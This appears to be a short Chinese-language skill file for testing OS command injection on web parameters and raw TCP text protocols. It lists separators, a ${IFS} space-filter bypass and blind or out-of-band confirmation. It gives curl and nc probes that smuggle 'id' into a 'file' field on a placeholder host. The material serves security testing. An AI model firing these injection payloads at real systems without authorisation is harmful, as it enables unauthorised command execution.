---
name: command-injection
description: "OS 命令拼接注入检测"
---

# 操作系统命令注入检测

- **多分隔符并测**：同时覆盖 Web 参数与原始 TCP 文本协议（分号、`|`、`&&`、`$()`），**只允许执行 `id`/`whoami` 等只读命令**。
- **有屏蔽/无回显转变形或盲注时间/带外**：如绕过空格用 `${IFS}`，确认执行后立即按通道巩固切换（不反复刷Web请求）。

```bash
curl -s -m 8 "http://<HOST>:<PORT>/endpoint?file=test;id;"
curl -s -m 8 -G "http://<HOST>:<PORT>/endpoint" --data-urlencode 'file=test|id'
curl -s -m 8 -G "http://<HOST>:<PORT>/endpoint" --data-urlencode 'file=test$(id)'
printf "VIEW test.txt; id;\n" | nc -w 3 <HOST> <PORT>
```
- **判据**：响应中返回明确的 `uid=<N>`、`gid=<N>` 或用户名，或带外监听收到回调回连。

